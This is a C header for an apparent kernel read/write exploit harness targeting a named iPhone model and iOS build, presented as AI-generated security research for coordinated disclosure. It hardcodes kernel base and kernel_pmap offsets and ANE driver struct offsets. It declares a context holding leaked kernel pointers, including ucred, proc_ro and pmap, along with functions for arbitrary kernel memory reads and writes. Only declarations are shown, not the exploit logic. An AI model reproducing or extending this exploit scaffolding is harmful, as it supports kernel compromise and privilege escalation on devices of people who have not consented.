#include "LaraKRW_prefix.h"
// libkrw.h — minimal libkrw-style kernel R/W harness for iPhone17,5 / iOS 27.0 (24A435)
// AI-generated security research; owner device only; coordinated disclosure.
#ifndef LIBKRW_H
#define LIBKRW_H

#include <stdint.h>
#include <stddef.h>

#ifdef __cplusplus
extern "C" {
#endif

typedef struct {
    int ready;
    uint64_t slide;         // KernelCache slide
    uint64_t kernel_base;   // 0xfffffff007004000 + slide
    uint64_t C;             // F2_LEAK sel0 calibration constant (out80 - *(u64*)T)
    uint64_t P;             // g_ANEDriver object
    uint64_t buckets;       // P+0x798
    uint64_t lock;          // P+0x7c8
    uint64_t cc;            // our ANE client context
    uint64_t task;          // our task
    uint64_t proc;          // task - 0x768
    uint64_t proc_ro;
    uint64_t ucred;
    uint64_t vm_map;
    uint64_t pmap;
    uint64_t kernel_pmap;   // 0xfffffff00b774990 + slide
    uint64_t kp_tte;
    uint64_t kp_ttep;
    uint64_t kp_delta;
    uint64_t pa_ucred;
    uint64_t pa_proc_ro;
    uint64_t ane_D;
    uint32_t ane_max;
    int cap_mode;       // 1 = raised max via D+0x7c, 2 = count reset fallback
} krw_ctx_t;

// Lifecycle
int krw_init(void);
void krw_fini(void);
void krw_request_cancel(void);
void krw_clear_cancel(void);
int krw_cancel_requested(void);
void krw_set_verbose(int v);
void krw_set_auto_unload(int v);
typedef void (*krw_progress_callback_t)(double progress, const char *status);
void krw_set_progress_callback(krw_progress_callback_t cb);
int krw_load_count(void);
const krw_ctx_t *krw_ctx(void);

// Address helpers
uint64_t kslide(void);
uint64_t kbase(void);
uint64_t ksym(const char *name);
int krw_is_kptr(uint64_t v);
int krw_va_to_pa(uint64_t va, uint64_t *pa);
int krw_is_mapped(uint64_t va);

// Read API
int kread64(uint64_t addr, uint64_t *out);
int kread32(uint64_t addr, uint32_t *out);
int kread16(uint64_t addr, uint16_t *out);
int kread8(uint64_t addr, uint8_t *out);
int kread_buf(uint64_t addr, void *buf, size_t len);

// Write API (64-bit store via x20 model; smaller widths via RMW)
int kwrite64(uint64_t addr, uint64_t val);
int kwrite64_exact(uint64_t addr, uint64_t val);
int kwrite32_exact(uint64_t addr, uint32_t val);
int kwrite32(uint64_t addr, uint32_t val);
int kwrite16(uint64_t addr, uint16_t val);
int kwrite8(uint64_t addr, uint8_t val);
int kwrite_buf(uint64_t addr, const void *buf, size_t len);

// Self-test (prints to stdout; returns 0 on success)
int krw_selftest(void);
int krw_stable_carrier_active(void);
int krw_hw_mte_enabled(void);
int krw_mte_carrier_only(void);
int krw_mte_degraded_mode(void);
void krw_suspend_carrier(void);
int krw_resume_carrier(void);

#ifdef __cplusplus
}
#endif
#endif
